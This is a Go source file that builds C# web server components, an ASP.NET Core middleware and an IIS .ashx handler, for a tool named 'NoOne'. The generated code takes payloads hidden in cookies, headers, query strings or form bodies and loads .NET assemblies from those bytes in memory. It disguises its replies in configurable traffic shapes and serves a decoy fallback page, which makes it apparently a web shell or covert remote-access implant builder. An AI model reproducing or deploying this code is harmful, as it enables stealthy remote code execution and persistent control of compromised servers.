package hooks

import (
	"fmt"
	"strings"

	"noone/internal/comm/traffic"
)

// ==================== .NET (ASP.NET Core 8+ & IIS .ashx) ====================

func formatCSharpStringArray(items []string, scriptBlock bool) string {
	if len(items) == 0 {
		return "new string[0]"
	}
	var b strings.Builder
	b.WriteString("new string[] { ")
	for i, s := range items {
		if i > 0 {
			b.WriteString(", ")
		}
		if scriptBlock {
			b.WriteString(QuoteScriptBlockDoubleString(s))
		} else {
			b.WriteString(QuoteDoubleString(s))
		}
	}
	b.WriteString(" }")
	return b.String()
}

func CsharpTrafficHelpers() string {
	return CsharpTrafficHelpersFor(traffic.TrafficProfile{
		Request: traffic.RequestSpec{Carrier: traffic.CarrierSpec{Type: traffic.CarrierMultipartField}},
	}, true)
}

func CsharpTrafficHelpersFor(tp traffic.TrafficProfile, includeAll bool) string {
	needAnchored := includeAll || tp.Request.Carrier.Type == traffic.CarrierTemplate
	needMultipart := includeAll || tp.Request.Carrier.Type == traffic.CarrierMultipartField
	var b strings.Builder
	b.WriteString(`static byte[] Bytes(string text) { return Encoding.UTF8.GetBytes(text); }
static byte[] ASCII(string text) { return Encoding.ASCII.GetBytes(text); }
static void Copy(byte[] source, int offset, byte[] target, int start, int count) { Buffer.BlockCopy(source, offset, target, start, count); }
static bool Matches(string actual, string op, string expected) {
if (op == "exists") return !string.IsNullOrEmpty(actual);
return actual != null && (op == "exact" && actual == expected || op == "prefix" && actual.StartsWith(expected, StringComparison.Ordinal) || op == "contains" && actual.IndexOf(expected, StringComparison.Ordinal) >= 0);
}
static Dictionary<string, List<string>> Fields(string raw, char separator, bool encoded) {
var map = new Dictionary<string, List<string>>(StringComparer.Ordinal);
if (string.IsNullOrEmpty(raw)) return map;
if (raw[0] == '?') raw = raw.Substring(1);
string[] parts = raw.Split(separator);
for (int i = 0; i < parts.Length; i++) {
string part = parts[i].Trim();
int split = part.IndexOf('=');
if (split <= 0) continue;
string key = part.Substring(0, split).Trim(), value = part.Substring(split + 1).Trim();
if (encoded) try {
key = Uri.UnescapeDataString(key.Replace('+', ' '));
value = Uri.UnescapeDataString(value.Replace('+', ' '));
} catch (UriFormatException) { continue; }
List<string> values;
if (!map.TryGetValue(key, out values)) map[key] = values = new List<string>();
values.Add(value);
}
return map;
}
static Dictionary<string, List<string>> Cookies(string raw) { return Fields(raw, ';', false); }
static Dictionary<string, List<string>> Query(string raw) { return Fields(raw, '&', true); }
static byte[] Slice(byte[] data, int start, int count) {
byte[] result = new byte[count];
Copy(data, start, result, 0, count);
return result;
}
`)
	if needAnchored || needMultipart {
		b.WriteString(`static int FindBytes(byte[] data, byte[] target, int from) {
for (int i = from; i <= data.Length - target.Length; i++) {
int offset = 0;
while (offset < target.Length && data[i + offset] == target[offset]) offset++;
if (offset == target.Length) return i;
}
return -1;
}
`)
	}
	if needAnchored {
		b.WriteString(`static byte[] ExtractAnchored(byte[] body, string left, string right) {
if (body == null) return null;
byte[] prefix = Bytes(left), suffix = Bytes(right);
int start = prefix.Length == 0 ? 0 : FindBytes(body, prefix, 0);
if (start < 0) return null;
start += prefix.Length;
int end = suffix.Length == 0 ? body.Length : FindBytes(body, suffix, start);
return end < start ? null : Slice(body, start, end - start);
}
`)
	}
	if needMultipart {
		b.WriteString(`static bool Disposition(string header, string field) {
int start = header.IndexOf("content-disposition:", StringComparison.OrdinalIgnoreCase);
if (start < 0) return false;
int end = header.IndexOf('\r', start);
string line = end < 0 ? header.Substring(start) : header.Substring(start, end - start), target = "name=\"" + field + "\"";
for (int from = 0;;) {
int index = line.IndexOf(target, from, StringComparison.Ordinal);
if (index < 0) return false;
if (index == 0 || line[index - 1] == ';' || line[index - 1] == ' ' || line[index - 1] == '\t') return true;
from = index + 1;
}
}
static byte[] ExtractMultipart(byte[] body, string type, string field) {
if (body == null || string.IsNullOrEmpty(type)) return null;
int marker = type.IndexOf("boundary=", StringComparison.OrdinalIgnoreCase);
if (marker < 0) return null;
string rest = type.Substring(marker + 9).Trim(), boundary;
if (rest[0] == '"') {
int end = rest.IndexOf('"', 1);
if (end < 0) return null;
boundary = rest.Substring(1, end - 1);
} else {
int end = rest.IndexOf(';');
boundary = (end < 0 ? rest : rest.Substring(0, end)).Trim();
}
if (boundary.Length == 0) return null;
byte[] delimiter = Bytes("--" + boundary), separator = new byte[]{13, 10, 13, 10};
for (int position = FindBytes(body, delimiter, 0); position >= 0;) {
int start = position + delimiter.Length;
if (start + 1 < body.Length && body[start] == 45 && body[start + 1] == 45) break;
if (start + 1 < body.Length && body[start] == 13 && body[start + 1] == 10) start += 2;
int next = FindBytes(body, delimiter, start);
if (next < 0) break;
int end = next, headerEnd = FindBytes(body, separator, start);
if (end >= 2 && body[end - 2] == 13 && body[end - 1] == 10) end -= 2;
if (headerEnd >= 0 && headerEnd < end && Disposition(Encoding.UTF8.GetString(body, start, headerEnd - start), field)) return Slice(body, headerEnd + 4, end - headerEnd - 4);
position = next;
}
return null;
}
`)
	}
	b.WriteString(`static byte[] Select(byte[] body, Dictionary<string, List<string>> cookies, Dictionary<string, List<string>> query, string header, string contentType) {
if (Carrier == "raw_body") return body;
`)
	if needAnchored {
		b.WriteString(`if (Carrier == "template") return ExtractAnchored(body, Left, Right);
`)
	}
	if needMultipart {
		b.WriteString(`if (Carrier == "multipart_field") return ExtractMultipart(body, contentType, Field);
`)
	}
	b.WriteString(`List<string> values = null;
if (Carrier == "form_field" && body != null) query = Query(Encoding.UTF8.GetString(body));
if (Carrier == "cookie") query = cookies;
if (Carrier == "header") return string.IsNullOrEmpty(header) ? null : Bytes(header);
if (Carrier != "query" && Carrier != "form_field" && Carrier != "cookie") return null;
if (query != null) query.TryGetValue(Field, out values);
return values != null && values.Count > 0 ? Bytes(values[0]) : null;
}
static bool Gate(string location, string name, string op, string expected, string contentType, string path, string header, Dictionary<string, List<string>> cookies, Dictionary<string, List<string>> query) {
if (location == "content_type") return Matches(contentType, op, expected);
if (location == "path") return Matches(path, op, expected);
Dictionary<string, List<string>> source = location == "cookie" ? cookies : query;
List<string> values = null;
if (location == "header") return Matches(header, op, expected);
if (source == null || !source.TryGetValue(name, out values)) return false;
for (int i = 0; i < values.Count; i++) if (Matches(values[i], op, expected)) return true;
return false;
}
static byte[] DecodeCarrier(byte[] raw, string encoding) {
if (raw == null || encoding == "raw") return raw;
string text = Encoding.UTF8.GetString(raw).Trim();
if (text.Length == 0) return null;
try {
if (encoding == "base64") return Convert.FromBase64String(text);
if (encoding == "base64url") {
if (text.IndexOf('+') >= 0 || text.IndexOf('/') >= 0) return null;
text = text.Replace('-', '+').Replace('_', '/').TrimEnd('=');
return Convert.FromBase64String(text + new string('=', (4 - text.Length % 4) % 4));
}
if (encoding == "hex" && text.Length % 2 == 0) {
byte[] bytes = new byte[text.Length / 2];
for (int i = 0; i < bytes.Length; i++) {
int high = Hex(text[i * 2]), low = Hex(text[i * 2 + 1]);
if (high < 0 || low < 0) return null;
bytes[i] = (byte)(high << 4 | low);
}
return bytes;
}
} catch { return null; }
return null;
}
static int Hex(char value) {
if (value >= '0' && value <= '9') return value - '0';
if (value >= 'a' && value <= 'f') return value - 'a' + 10;
return value >= 'A' && value <= 'F' ? value - 'A' + 10 : -1;
}
static byte[] EncodeCarrier(byte[] raw, string encoding) {
if (raw == null || encoding == "raw") return raw;
if (encoding == "base64") return Bytes(Convert.ToBase64String(raw));
if (encoding == "base64url") return Bytes(Convert.ToBase64String(raw).Replace('+', '-').Replace('/', '_').TrimEnd('='));
if (encoding == "hex") {
byte[] bytes = new byte[raw.Length * 2];
for (int i = 0; i < raw.Length; i++) {
bytes[i * 2] = (byte)"0123456789abcdef"[raw[i] >> 4];
bytes[i * 2 + 1] = (byte)"0123456789abcdef"[raw[i] & 15];
}
return bytes;
}
return null;
}
static byte[] Respond(byte[] encoded) {
if (Output == "raw_body") return encoded;
byte[] prefix = Bytes(Prefix), suffix = Bytes(Suffix), body = new byte[prefix.Length + encoded.Length + suffix.Length];
Copy(prefix, 0, body, 0, prefix.Length);
Copy(encoded, 0, body, prefix.Length, encoded.Length);
Copy(suffix, 0, body, prefix.Length + encoded.Length, suffix.Length);
return body;
}`)
	return b.String()
}
func GenerateDotNetWithTrafficProfile(pskHex, keyTag, siteBaseIDHex string, tp traffic.TrafficProfile) *BuildResult {
	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)
	bootstrap := dotnetBootstrapTemplateFor(7, `static AssemblyLoadContext LoadContext;`, `LoadContext=new AssemblyLoadContext("noone-connector-"+Tag,isCollectible:true);
using (MemoryStream input=new MemoryStream(raw,false))
{
Assembly assembly=LoadContext.LoadFromStream(input);
Type connectorType=assembly.GetType("NoOneConnector",true);
return Activator.CreateInstance(connectorType,new object[]{Psk,Site,RuntimeFlags,new StreamHost.HostHook()});
}`, `StreamHost.Uninstall();`, `StreamHost.Uninstall();
if(LoadContext!=null)LoadContext.Unload();
LoadContext=null;`)

	content := fmt.Sprintf(`using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Reflection;
using System.Runtime.Loader;
using System.Security.Cryptography;
using System.Text;
using System.Threading.Tasks;
using Microsoft.AspNetCore.Builder;
using Microsoft.AspNetCore.Http;
namespace NoOne.Management
{
public static class NoOneManagementExtensions
{

const string Secret=%s;
const string SiteID=%s;
const string Tag=%s;
const int FrameMin=72;
const int WireMax=%d;
const int CarrierMax=%d;
const int RequestMax=%d;
const string CfgReqMethod=%s;
const string RequestType=%s;
static readonly string[]Rules=%s;
const string Carrier=%s;
const string Field=%s;
const string Left=%s;
const string Right=%s;
const string Decode=%s;
const int Status=%d;
const string ResponseType=%s;
static readonly string[]Headers=%s;
static readonly byte[]Empty=new byte[0];
const bool HasCache=%t;
const string Output=%s;
const string OutputField=%s;
const string Prefix=%s;
const string Suffix=%s;
const string Encode=%s;
public static IApplicationBuilder UseNoOneManagement(this IApplicationBuilder app){return app.Use(HandleAsync);}
public static async Task HandleAsync(HttpContext context,Func<Task>next)
{
bool isStream=StreamHost.IsStream(context);
var cookies=Cookies(context.Request.Headers["Cookie"].ToString());
var query=Query(context.Request.QueryString.Value??"");
if (!CheckGate(context,cookies,query,isStream)){await next();return;}
if (isStream&&await StreamHost.HandleStream(context,next))return;
byte[]body=null;
bool bufferedBody=false;
bool isBody=Carrier=="raw_body"||Carrier=="template"||Carrier=="form_field"||Carrier=="multipart_field";
if (isBody)
{
var declaredLen=context.Request.ContentLength;
if (declaredLen.HasValue&&declaredLen.Value>RequestMax){await next();return;}
context.Request.EnableBuffering(bufferThreshold:RequestMax);
bufferedBody=true;
using var input=new MemoryStream();
var buffer=new byte[8192];
int total=0,read;
while ((read=await context.Request.Body.ReadAsync(buffer.AsMemory(0,buffer.Length),context.RequestAborted))>0)
{
total+=read;
if (total>RequestMax){body=null;break;}
input.Write(buffer,0,read);
}
if (total<=RequestMax)body=input.ToArray();
}
byte[]carrier=Select(body,cookies,query,context.Request.Headers[Field],context.Request.ContentType??"");
byte[]wire=DecodeCarrier(carrier,Decode);
if (wire!=null&&wire.Length>=FrameMin&&wire.Length<=WireMax)
{
byte[]outWire=null;
byte[][]ack=new byte[1][];
if((wire[3]&0x40)!=0){if(await StreamHost.HandleDuplex(context,wire,ack)){if(ack[0]==null)return;outWire=ack[0];}}
else if((wire[3]&0x40)==0)try {outWire=ProcessFrame(wire);}catch {outWire=null;}
if (outWire!=null)
{
await WriteResponse(context,outWire);
return;
}
}
if (bufferedBody)context.Request.Body.Position=0;
await next();
}
static object[] DuplexFormat(){return new object[]{Output,Encode,Prefix,Suffix,Headers,Status};}
static async Task WriteResponse(HttpContext context,byte[]outWire)
{
byte[]enc=EncodeCarrier(outWire,Encode);
if (enc==null||((Output=="header"||Output=="cookie")&&enc.Length>CarrierMax)){context.Response.StatusCode=500;return;}
context.Response.StatusCode=Status;
if (!HasCache)context.Response.Headers["Cache-Control"]="no-store";
for (int i=0;i+1<Headers.Length;i+=2)context.Response.Headers[Headers[i]]=Headers[i+1];
if (ResponseType.Length>0)context.Response.ContentType=ResponseType;
if (Output=="header")context.Response.Headers[OutputField]=Encoding.UTF8.GetString(enc);
else if (Output=="cookie")context.Response.Headers.Append("Set-Cookie",OutputField+"="+Encoding.UTF8.GetString(enc)+"; Path=/; HttpOnly");
else
{
byte[]response=Respond(enc);
context.Response.ContentLength=response.Length;
if (response.Length>0)await context.Response.Body.WriteAsync(response,context.RequestAborted);
}
}
static bool CheckGate(HttpContext context,Dictionary<string,List<string>>cookies,Dictionary<string,List<string>>query,bool isStream)
{
string rawCT=context.Request.ContentType??"";
if (!isStream&&(!string.Equals(context.Request.Method,CfgReqMethod,StringComparison.OrdinalIgnoreCase)||!Matches(rawCT.Split(';')[0].Trim(),"exact",RequestType)))return false;
for (int i=0;i+3<Rules.Length;i+=4)
{
if (isStream&&Rules[i]=="content_type")continue;
if (!Gate(Rules[i],Rules[i+1],Rules[i+2],Rules[i+3],rawCT,context.Request.Path.Value??"",context.Request.Headers[Rules[i+1]],cookies,query))return false;
}
return true;
}
%s
%s
%s
}
}
`,
		QuoteDoubleString(pskHex),
		QuoteDoubleString(siteBaseIDHex),
		QuoteDoubleString(keyTag),
		traffic.MaxWireFrameBytes,
		traffic.MaxNonBodyCarrierBytes,
		tp.MaxEncodedRequestBytes(),
		QuoteDoubleString(tp.Request.Method),
		QuoteDoubleString(reqCT),
		formatCSharpStringArray(flattenMatchRules(tp.Request.Match), false),
		QuoteDoubleString(tp.Request.Carrier.Type),
		QuoteDoubleString(tp.Request.Carrier.FieldName),
		QuoteDoubleString(tp.Request.Carrier.LeftAnchor),
		QuoteDoubleString(tp.Request.Carrier.RightAnchor),
		QuoteDoubleString(tp.Request.Encoding),
		tp.Response.StatusCode,
		QuoteDoubleString(tp.Response.ContentType),
		formatCSharpStringArray(flattenHeaderPairs(tp.Response.Headers), false),
		hasCacheControlHeader(tp.Response.Headers),
		QuoteDoubleString(tp.Response.Carrier.Type),
		QuoteDoubleString(tp.Response.Carrier.FieldName),
		QuoteDoubleString(respPrefix),
		QuoteDoubleString(respSuffix),
		QuoteDoubleString(tp.Response.Encoding),
		CsharpTrafficHelpersFor(tp, false),
		dotnetCoreHostTemplate,
		bootstrap,
	)
	deployGuide := `###ASP.NET Core Deployment Guide
1.Add NoOneMiddleware.cs to the application and register app.UseNoOneManagement().
2.Configure the endpoint URL and connection contract in NoOne Control.`
	rollbackGuide := `###ASP.NET Core Rollback Guide
1.Remove app.UseNoOneManagement()and the generated source,then redeploy.`
	return &BuildResult{
		Runtime:       "dotnet",
		Profile:       "aspnet-core",
		Filename:      "NoOneMiddleware.cs",
		ContentType:   "text/plain; charset=utf-8",
		Content:       content,
		DeployGuide:   deployGuide,
		RollbackGuide: rollbackGuide,
		SHA256:        SHA256HexString(content),
	}
}

func GenerateDotNetAshxWithTrafficProfile(pskHex, keyTag, siteBaseIDHex string, tp traffic.TrafficProfile) *BuildResult {
	respPrefix, respSuffix := splitResponseTemplate(tp.Response)
	reqCT := canonicalMediaType(tp.Request.ContentType)
	bootstrap := dotnetBootstrapTemplateFor(4, "", `Assembly assembly=Assembly.Load(raw);
Type connectorType=assembly.GetType("NoOneConnector",true);
return Activator.CreateInstance(connectorType,new object[]{Psk,Site,RuntimeFlags,new HostHook()});`, "", "")

	content := fmt.Sprintf(`<%%@ WebHandler Language="C#" Class="NoOneAspNetHandler" %%>
using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Reflection;
using System.Security.Cryptography;
using System.Text;
using System.Threading;
using System.Web;
public sealed class NoOneAspNetHandler:IHttpHandler
{

const string Secret=%s;
const string SiteID=%s;
const string Tag=%s;
const int FrameMin=72;
const int WireMax=%d;
const int CarrierMax=%d;
const int RequestMax=%d;
const string CfgReqMethod=%s;
const string RequestType=%s;
static readonly string[]Rules=%s;
const string Carrier=%s;
const string Field=%s;
const string Left=%s;
const string Right=%s;
const string Decode=%s;
const int Status=%d;
const string ResponseType=%s;
static readonly string[]Headers=%s;
static readonly byte[]Empty=new byte[0];
const bool HasCache=%t;
const string Output=%s;
const string OutputField=%s;
const string Prefix=%s;
const string Suffix=%s;
const string Encode=%s;
const int FallbackStatus=%d;
const string FallbackType=%s;
const string FallbackBody=%s;
public bool IsReusable{get{return true;}}
public void ProcessRequest(HttpContext context)
{
byte[]outWire=null;
string rawCT=context.Request.ContentType??"";
var cookies=Cookies(context.Request.Headers["Cookie"]??"");
var query=Query(context.Request.Url!=null?context.Request.Url.Query:"");
bool gateOk=string.Equals(context.Request.HttpMethod,CfgReqMethod,StringComparison.OrdinalIgnoreCase)&&Matches(rawCT.Split(';')[0].Trim(),"exact",RequestType);
for (int i=0;gateOk&&i+3<Rules.Length;i+=4)gateOk=Gate(Rules[i],Rules[i+1],Rules[i+2],Rules[i+3],rawCT,context.Request.Path??"",context.Request.Headers[Rules[i+1]],cookies,query);
if (gateOk)
{
byte[]body=null;
if (Carrier=="raw_body"||Carrier=="template"||Carrier=="form_field"||Carrier=="multipart_field")
{
if (context.Request.ContentLength<=RequestMax)
{
using (MemoryStream input=new MemoryStream())
{
byte[]buffer=new byte[8192];
int total=0,read;
while ((read=context.Request.InputStream.Read(buffer,0,buffer.Length))>0)
{
total+=read;
if (total>RequestMax)break;
input.Write(buffer,0,read);
}
if (total<=RequestMax)body=input.ToArray();
}
}
}
byte[]carrier=Select(body,cookies,query,context.Request.Headers[Field],context.Request.ContentType??"");
byte[]wire=DecodeCarrier(carrier,Decode);
if (wire!=null&&wire.Length>=FrameMin&&wire.Length<=WireMax)
{
byte[][]ack=new byte[1][];
if((wire[3]&0x40)!=0){if(HandleDuplex(wire,ack)){if(ack[0]==null)return;outWire=ack[0];}else{WriteFallback(context);return;}}
else if((wire[3]&0x40)==0)try {outWire=ProcessFrame(wire);}catch {outWire=null;}
}
}
if (outWire!=null)
{
WriteResponse(context,outWire);
return;
}
if(context.Request.InputStream.CanSeek)context.Request.InputStream.Position=0;
WriteFallback(context);
}
%s
%s
%s
}
`,
		QuoteScriptBlockDoubleString(pskHex),
		QuoteScriptBlockDoubleString(siteBaseIDHex),
		QuoteScriptBlockDoubleString(keyTag),
		traffic.MaxWireFrameBytes,
		traffic.MaxNonBodyCarrierBytes,
		tp.MaxEncodedRequestBytes(),
		QuoteScriptBlockDoubleString(tp.Request.Method),
		QuoteScriptBlockDoubleString(reqCT),
		formatCSharpStringArray(flattenMatchRules(tp.Request.Match), true),
		QuoteScriptBlockDoubleString(tp.Request.Carrier.Type),
		QuoteScriptBlockDoubleString(tp.Request.Carrier.FieldName),
		QuoteScriptBlockDoubleString(tp.Request.Carrier.LeftAnchor),
		QuoteScriptBlockDoubleString(tp.Request.Carrier.RightAnchor),
		QuoteScriptBlockDoubleString(tp.Request.Encoding),
		tp.Response.StatusCode,
		QuoteScriptBlockDoubleString(tp.Response.ContentType),
		formatCSharpStringArray(flattenHeaderPairs(tp.Response.Headers), true),
		hasCacheControlHeader(tp.Response.Headers),
		QuoteScriptBlockDoubleString(tp.Response.Carrier.Type),
		QuoteScriptBlockDoubleString(tp.Response.Carrier.FieldName),
		QuoteScriptBlockDoubleString(respPrefix),
		QuoteScriptBlockDoubleString(respSuffix),
		QuoteScriptBlockDoubleString(tp.Response.Encoding),
		tp.Response.FallbackStatus,
		QuoteScriptBlockDoubleString(tp.Response.FallbackContentType),
		QuoteScriptBlockDoubleString(tp.Response.FallbackBody),
		CsharpTrafficHelpersFor(tp, false),
		dotnetAshxHostTemplate,
		bootstrap,
	)

	deployGuide := `###IIS Handler Deployment Guide
1.Deploy noone.ashx to the IIS application root.
2.Configure the handler URL and connection contract in NoOne Control.`
	rollbackGuide := `###IIS Handler Rollback Guide
1.Delete noone.ashx from the IIS application root.`
	return &BuildResult{
		Runtime:       "dotnet",
		Profile:       "iis-ashx",
		Filename:      "noone.ashx",
		ContentType:   "text/plain; charset=utf-8",
		Content:       content,
		DeployGuide:   deployGuide,
		RollbackGuide: rollbackGuide,
		SHA256:        SHA256HexString(content),
	}
}
